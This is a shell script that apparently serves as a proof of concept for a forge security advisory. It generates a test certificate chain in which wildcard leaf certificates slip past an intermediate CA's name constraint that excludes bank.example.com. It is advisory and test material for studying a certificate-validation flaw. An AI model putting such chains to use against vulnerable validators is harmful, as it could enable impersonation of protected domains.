#!/bin/sh
# Security Advisory PoC (test chain for ghsa-v534-89xw-5wvm.js)
#
# https://github.com/digitalbazaar/forge/security/advisories/GHSA-v534-89xw-5wvm
#
# Mercury-Redstone Research (@mercury-redstone-research)
# Build a test PKI with openssl in DIR (a scratch directory):
#   root CA  ->  intermediate CA with nameConstraints "excluded;DNS:bank.example.com"
#   leaf-wild.pem    SAN DNS:*.example.com        (wildcard that also covers bank.example.com)
#   leaf-excluded.pem SAN DNS:bank.example.com    (control: must be rejected)
#   leaf-wild2.pem   SAN DNS:ba*.example.com      (partial wildcard, also covers bank.example.com)
#   leaf-ok.pem      SAN DNS:www.example.com      (control: must be accepted)
# Usage: make_chain.sh DIR
set -e
D="$1"
mkdir -p "$D"
cd "$D"
cat > ext.cnf <<'EOF'
[ root ]
basicConstraints = critical, CA:TRUE
keyUsage = critical, keyCertSign, cRLSign
subjectKeyIdentifier = hash
[ inter ]
basicConstraints = critical, CA:TRUE, pathlen:0
keyUsage = critical, keyCertSign, cRLSign
nameConstraints = critical, excluded;DNS:bank.example.com
subjectKeyIdentifier = hash
authorityKeyIdentifier = keyid
[ leaf_wild ]
basicConstraints = critical, CA:FALSE
keyUsage = critical, digitalSignature, keyEncipherment
extendedKeyUsage = serverAuth
subjectAltName = DNS:*.example.com
[ leaf_excluded ]
basicConstraints = critical, CA:FALSE
keyUsage = critical, digitalSignature, keyEncipherment
extendedKeyUsage = serverAuth
subjectAltName = DNS:bank.example.com
[ leaf_wild2 ]
basicConstraints = critical, CA:FALSE
keyUsage = critical, digitalSignature, keyEncipherment
extendedKeyUsage = serverAuth
subjectAltName = DNS:ba*.example.com
[ leaf_ok ]
basicConstraints = critical, CA:FALSE
keyUsage = critical, digitalSignature, keyEncipherment
extendedKeyUsage = serverAuth
subjectAltName = DNS:www.example.com
EOF
q() { "$@" >/dev/null 2>&1; }
q openssl req -x509 -newkey rsa:2048 -nodes -keyout root.key -out root.pem -days 3650 -sha256 \
  -subj "/CN=Test Root CA" -addext "basicConstraints=critical,CA:TRUE" \
  -addext "keyUsage=critical,keyCertSign,cRLSign"
q openssl req -newkey rsa:2048 -nodes -keyout inter.key -out inter.csr -subj "/CN=Constrained Intermediate CA"
q openssl x509 -req -in inter.csr -CA root.pem -CAkey root.key -CAcreateserial -out inter.pem -days 3650 -sha256 -extfile ext.cnf -extensions inter
for l in wild wild2 excluded ok; do
  q openssl req -newkey rsa:2048 -nodes -keyout leaf-$l.key -out leaf-$l.csr -subj "/O=Test leaf $l"
  q openssl x509 -req -in leaf-$l.csr -CA inter.pem -CAkey inter.key -CAcreateserial -out leaf-$l.pem -days 825 -sha256 -extfile ext.cnf -extensions leaf_$l
done
ls *.pem
